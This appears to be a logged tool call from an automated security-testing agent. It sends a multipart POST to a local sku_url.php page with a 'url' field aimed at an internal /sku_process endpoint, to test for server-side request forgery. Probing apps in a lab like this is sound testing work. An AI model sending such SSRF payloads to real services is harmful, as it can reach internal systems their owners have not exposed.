# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_url.php forwards multipart/form-data POST body to internal /sku_process endpoint","directly_call_identifier":"test_sku_url_ssrf_multipart_forward","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"url\"\n\nhttp://127.0.0.1:4455/sku_process\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"sku\"\n\ntest123\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"name\"\n\ntest\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"description\"\n\ntest\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","content-type":"multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","method":"POST","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"id":"test_sku_url_ssrf_post_body_forward","op":"doing"}]}
```

